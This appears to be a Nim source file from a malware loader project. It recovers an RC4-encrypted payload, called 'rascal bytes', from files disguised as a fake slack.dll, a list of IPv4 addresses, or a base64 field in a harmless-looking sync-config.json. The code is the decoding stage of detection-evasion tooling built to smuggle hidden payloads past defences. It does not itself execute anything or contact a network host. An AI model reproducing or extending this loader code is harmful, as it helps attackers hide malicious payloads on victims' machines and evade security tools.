## payload.nim — decode the disguised, RC4-masked artifact produced by
## pkg/loaderpack (Go) back into the raw rascal bytes.
##
## Wire format (must stay in lockstep with pkg/loaderpack):
##   framed   = uint32be(len(payload)) || rc4(key, payload)
##   artifact = disguise-encode(framed)
##
## Decode: disguise-decode -> read 4-byte length -> slice ciphertext -> rc4.

import std/[base64, strutils]
import ./rc4

type
  Disguise* = enum
    dRaw     ## framed ciphertext verbatim (e.g. slack.dll)
    dIPv4    ## dotted-quad list (ip4_list.txt)
    dJSON    ## base64 in a benign sync-config.json

proc toBytes(s: string): seq[byte] =
  result = newSeq[byte](s.len)
  for i, c in s:
    result[i] = byte(c)

proc bigEndianU32(b: openArray[byte]): int =
  (int(b[0]) shl 24) or (int(b[1]) shl 16) or (int(b[2]) shl 8) or int(b[3])

proc decodeIPv4(data: string): seq[byte] =
  for rawLine in data.splitLines:
    let line = rawLine.strip
    if line.len == 0:
      continue
    let parts = line.split('.')
    if parts.len != 4:
      raise newException(ValueError, "loaderpack: malformed ipv4 line: " & line)
    for p in parts:
      let v = parseInt(p)
      if v < 0 or v > 255:
        raise newException(ValueError, "loaderpack: bad octet: " & p)
      result.add byte(v)

## extractJSONString pulls the string value of "<field>" from a flat JSON object.
## Intentionally minimal (no std/json) so it mirrors Go's extractJSONString and
## keeps the loader tiny — the format is ours, not arbitrary JSON.
proc extractJSONString(s, field: string): string =
  let needle = "\"" & field & "\""
  let i = s.find(needle)
  if i < 0:
    raise newException(ValueError, "loaderpack: field not found: " & field)
  var rest = s[i + needle.len .. ^1]
  let c = rest.find(':')
  if c < 0:
    raise newException(ValueError, "loaderpack: no colon after " & field)
  rest = rest[c + 1 .. ^1]
  let q1 = rest.find('"')
  if q1 < 0:
    raise newException(ValueError, "loaderpack: no opening quote for " & field)
  rest = rest[q1 + 1 .. ^1]
  let q2 = rest.find('"')
  if q2 < 0:
    raise newException(ValueError, "loaderpack: no closing quote for " & field)
  result = rest[0 ..< q2]

proc disguiseFor*(path: string): Disguise =
  ## Pick the disguise from a conventional filename/extension.
  let p = path.toLowerAscii
  if p.endsWith(".txt"):
    dIPv4
  elif p.endsWith(".json"):
    dJSON
  else:
    dRaw

proc recoverPayload*(artifact: string, key: openArray[byte], d: Disguise): seq[byte] =
  ## Reverse pkg/loaderpack.Encode: returns the raw rascal bytes.
  var framed: seq[byte]
  case d
  of dRaw:
    framed = toBytes(artifact)
  of dIPv4:
    framed = decodeIPv4(artifact)
  of dJSON:
    framed = toBytes(decode(extractJSONString(artifact, "sync")))
  if framed.len < 4:
    raise newException(ValueError, "loaderpack: truncated payload")
  let n = bigEndianU32(framed)
  if n > framed.len - 4:
    raise newException(ValueError, "loaderpack: length header exceeds ciphertext")
  result = rc4Crypt(key, framed[4 ..< 4 + n])
